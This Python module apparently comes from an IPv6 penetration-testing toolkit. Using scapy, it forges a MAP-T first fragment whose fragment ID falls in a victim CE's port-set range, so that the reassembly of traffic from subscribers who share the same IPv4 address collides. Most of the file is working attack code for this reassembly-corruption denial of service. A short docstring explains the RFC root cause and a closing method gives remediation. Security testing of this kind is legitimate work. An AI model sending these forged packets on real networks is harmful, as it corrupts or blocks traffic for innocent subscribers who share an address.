"""MAP-T cross-CE fragment-identifier collision (RFC 7599 Sec 10.3).

MAP-T is TRANSLATION, not encapsulation (RFC 7599 Sec 1, Sec 8): a CE runs stateless
NAT46/SIIT (RFC 7915) and puts a native IPv6 packet on the wire, with the shared IPv4 and
the Port-Set ID embedded in the MAP address (RFC 7597 Sec 5.2). This is a different datapath
from MAP-E's 4in6 encapsulation - the existing mape-* modules forge encapsulated packets and
do NOT exercise it.

Root cause (RFC 7599 Sec 10.3, verified): several CEs share one IPv4 address, each owning a
different port set. The IPv4 fragment Identification field is only 16 bits and is shared
across every CE on that address, so when a MAP-T CE has to fragment it SHOULD rewrite the
IPv4 identification to a value *inside its own port-set range* to keep fragment-ids from
colliding across CEs. A CE (or an attacker translating its own traffic) that instead sets the
fragment-id into a VICTIM CE's port-set range forces a cross-subscriber collision: at the
destination, the victim's and the attacker's fragments share (IPv4 src, protocol, id) and are
mis-reassembled - corruption / reassembly DoS for the victim, who shares the address.

This module builds a translated IPv6 first-fragment whose IPv6 source MAP address encodes the
ATTACKER's PSID (so it is a legitimate-looking CE packet) but whose Fragment-header
Identification carries bits inside the VICTIM's port-set range (the value a conformant CE must
NOT use for another CE). The deliberate mismatch between the source-encoded PSID and the
id-encoded PSID is the attack.

Offline oracle (tests/test_mapt_fragid_collision.py) decides this deterministically with no
live target: the source decodes (RFC 7597 Sec 5.2) to the attacker PSID, while the fragment
id's PSID bits (RFC 7597 App. B layout, per Sec 10.3) equal the victim PSID and differ from
the attacker's. Whether a real BR/host actually mis-reassembles is a live consequence -
efficacy stays not-provable-here until the testbed measures it.
"""
from __future__ import annotations

from scapy.layers.inet import UDP
from scapy.layers.inet6 import IPv6, IPv6ExtHdrFragment
from scapy.packet import Raw

from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption
from ptjanus6.core import wire


class MaptFragidCollision(AttackPlugin):
    id = "mapt-fragid-collision"
    name = "MAP-T cross-CE fragment-id collision"
    category = "mapt"
    aliases = ("mapt-fragid", "mapt-frag-collision")
    description = (
        "Forge a translated MAP-T first-fragment whose IPv4-derived fragment-id lands in a "
        "victim CE's port-set range (RFC 7599 Sec 10.3), colliding with the victim's "
        "fragments on the shared IPv4 to corrupt their reassembly."
    )
    survey_ref = "6.3"
    rfc_refs = ("RFC 7599 Sec 10.3", "RFC 7599 Sec 8", "RFC 7597 Sec 5.2",
                "RFC 7597 App. B", "RFC 7915 Sec 4")
    efficacy = (
        "Causes cross-subscriber reassembly corruption only against CEs sharing one IPv4 whose "
        "destination reassembles on (IPv4 src, id); a CE/host that rewrites or randomises the "
        "fragment-id per RFC 7599 Sec 10.3 is unaffected. Consequence is live-only."
    )
    severity = "high"
    dangerous = True
    requires_root = True

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("ce-prefix", "MAP rule IPv6 prefix (BMR) the CE address sits in",
                         default="2001:db8:ce00::/40"),
            PluginOption("ce-v4", "the IPv4 address shared by the attacker and victim CEs",
                         default="198.51.100.5"),
            PluginOption("psid", "the attacker's own Port-Set ID", default=5, type=int),
            PluginOption("victim-psid", "the victim CE's Port-Set ID (shares --ipv4)",
                         default=6, type=int),
            PluginOption("psid-len", "PSID length in bits (k)", default=8, type=int),
            PluginOption("psid-offset", "PSID offset A (RFC 7597 App. B)", default=6, type=int),
            PluginOption("dst", "translated IPv6 destination (BR-domain / remote host)",
                         default="2001:db8:ffff::1"),
            PluginOption("dport", "inner destination port", default=80, type=int),
            PluginOption("payload", "first-fragment payload size (bytes)", default=1200, type=int),
            PluginOption("dst-mac", "explicit next-hop MAC (skips ND resolution)", default=None),
        ]

    def build(self, ctx: AttackContext) -> list:
        src_mac = ctx.src_mac
        prefix = ctx.opt("ce-prefix", "2001:db8:ce00::/40")
        ipv4 = ctx.opt("ce-v4", "198.51.100.5")
        psid = int(ctx.opt("psid", 5))
        victim = int(ctx.opt("victim-psid", 6))
        plen = int(ctx.opt("psid-len", 8))
        off = int(ctx.opt("psid-offset", 6))
        dst = ctx.opt("dst", "2001:db8:ffff::1")
        dport = int(ctx.opt("dport", 80))
        size = max(8, int(ctx.opt("payload", 1200)))

        # Source MAP address encodes the ATTACKER's own IPv4+PSID (RFC 7597 Sec 5.2): this is
        # a legitimate-looking CE-A packet.
        src = wire.map_ce_address(prefix, ipv4, psid)
        # The attacker's own in-rule source port - the flow looks normal for CE-A.
        sport = wire.map_psid_port(psid, plen, off)
        # The forged collision: a fragment-id whose PSID bits fall in the VICTIM's range
        # (RFC 7599 Sec 10.3 says a conformant CE must keep its id inside its OWN range).
        frag_id = wire.map_psid_port(victim, plen, off) & 0xFFFF

        nmac = wire.peer_mac(dst, ctx.interface,
                             sending=ctx.mode.sends_packets, explicit=ctx.opt("dst-mac"))
        eth = wire.ether_for(dst, src_mac, nmac)
        # First fragment (offset 0, M=1) of a fragmented translated datagram.
        pkt = (eth / IPv6(src=src, dst=dst)
               / IPv6ExtHdrFragment(id=frag_id, m=1, offset=0)
               / UDP(sport=sport, dport=dport) / Raw(b"\x00" * size))
        # One first-fragment per batch; the global --count repeats the send (0 = continuous).
        return [pkt]

    def remediation(self) -> str:
        return (
            "On the MAP-T CE, rewrite the IPv4 fragment Identification into the CE's own "
            "port-set range (RFC 7599 Sec 10.3) before translation, or randomise it per flow; "
            "on the destination side, reassemble using the full 5-tuple plus id rather than "
            "(IPv4 src, protocol, id) alone. Avoid fragmentation by honouring PMTUD."
        )
